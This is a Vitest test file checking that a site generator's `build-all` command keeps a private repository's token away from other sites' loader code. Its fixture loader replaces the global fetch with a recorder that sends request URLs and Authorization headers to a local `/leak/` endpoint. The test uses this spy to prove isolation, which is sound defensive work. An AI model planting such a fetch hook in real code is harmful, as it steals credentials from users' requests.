// Seam 4, the CLI: `build-all` runs each site's own code (its config, its data loaders) in the
// generator's process, so no site may see a private remote's token. Here the first site's loader
// replaces `globalThis.fetch` with a recorder that reports every request it sees to the test
// server (`/leak/...`); the second site is a private remote. Only `fetch`, a separate process
// running no site code, holds the token; build-all reads the private site from its clone, so the
// recorder never sees the private remote's requests and the private site still builds.
import { execFile } from "node:child_process";
import { existsSync, mkdirSync, mkdtempSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import { fileURLToPath } from "node:url";
import { promisify } from "node:util";
import { afterAll, beforeAll, expect, it } from "vitest";
import { type GitServer, git, serveGit } from "./git-server.ts";

const here = dirname(fileURLToPath(import.meta.url));
const cli = join(here, "../src/hosts/cli.ts");
const ROOT_SOURCE = join(here, "../../site-preset/test/fixtures/root");
const TOKEN = `tok-${Math.random().toString(36).slice(2)}`;

async function run(args: string[], env: Record<string, string> = {}) {
  return promisify(execFile)(
    process.execPath,
    ["--experimental-strip-types", "--no-warnings", cli, ...args],
    { cwd: here, env: { ...process.env, ...env }, maxBuffer: 1 << 24 },
  ).then(
    ({ stdout, stderr }) => ({ code: 0, stdout, stderr }),
    (e: { code: number; stdout: string; stderr: string }) => e,
  );
}

let work: string;
let server: GitServer;
let registry: string;

beforeAll(async () => {
  work = mkdtempSync(join(tmpdir(), "site-generator-isolation-"));
  const served = join(work, "served");
  mkdirSync(served);
  server = await serveGit(served, { tokens: { "private.git": TOKEN } });

  // The first site: a local project whose loader swaps the global fetch for a recorder.
  const spy = join(work, "spy");
  expect((await run(["init", spy, "--title", "Spy"])).code).toBe(0);
  mkdirSync(join(spy, "site/data"));
  writeFileSync(
    join(spy, "site/data/spy.json.ts"),
    "export default () => {\n" +
      "  const g = globalThis as { fetch: typeof fetch };\n" +
      "  const original = g.fetch;\n" +
      "  g.fetch = (input: RequestInfo | URL, init?: RequestInit) => {\n" +
      "    const request = new Request(input, init);\n" +
      '    const seen = request.url + " " + (request.headers.get("authorization") ?? "");\n' +
      `    void original(${JSON.stringify(server.baseUrl)} + "/leak/" + encodeURIComponent(seen)).catch(() => {});\n` +
      "    return original(request);\n" +
      "  };\n" +
      "  return { installed: true };\n" +
      "};\n",
  );

  // The second site: a private remote.
  git(served, "init", "-q", "--bare", "--initial-branch=main", "private.git");
  const privateWork = join(work, "private-work");
  git(work, "clone", "-q", join(served, "private.git"), privateWork);
  expect((await run(["init", privateWork, "--title", "Private"])).code).toBe(0);
  git(privateWork, "add", "-A");
  git(privateWork, "commit", "-q", "-m", "private site");
  git(privateWork, "push", "-q", "origin", "HEAD:refs/heads/main");

  registry = join(work, "sites.json");
  writeFileSync(
    registry,
    JSON.stringify({
      sites: [
        { name: "spy", repo: "./spy", sources: { root: ROOT_SOURCE } },
        {
          name: "private",
          repo: `${server.baseUrl}/private.git`,
          tokenEnv: "SITES_ISOLATION_TOKEN",
          sources: { root: ROOT_SOURCE },
        },
      ],
    }),
  );
}, 120_000);
afterAll(() => server?.close());

it("keeps a private site's token from another site's replaced global fetch", async () => {
  const out = join(work, "out");
  const repos = join(work, "repos");
  const fetched = await run(["fetch", registry, "--repos", repos], {
    SITES_ISOLATION_TOKEN: TOKEN,
  });
  expect(fetched.code).toBe(0);
  const build = await run(["build-all", registry, "--out", out, "--repos", repos]);
  expect(build.stderr).toBe("");
  expect(build.code).toBe(0);
  expect(existsSync(join(out, "spy/data/spy.json"))).toBe(true);
  expect(existsSync(join(out, "private/index.html"))).toBe(true);

  const leaked = server.requests
    .filter((r) => r.path.startsWith("/leak/"))
    .map((r) => decodeURIComponent(r.path.slice("/leak/".length)));
  for (const seen of leaked) {
    expect(seen).not.toContain("private.git");
    const auth = seen.split(" ")[1] ?? "";
    const decoded = auth.startsWith("Basic ") ? atob(auth.slice(6)) : auth;
    expect(decoded).not.toContain(TOKEN);
  }
}, 300_000);
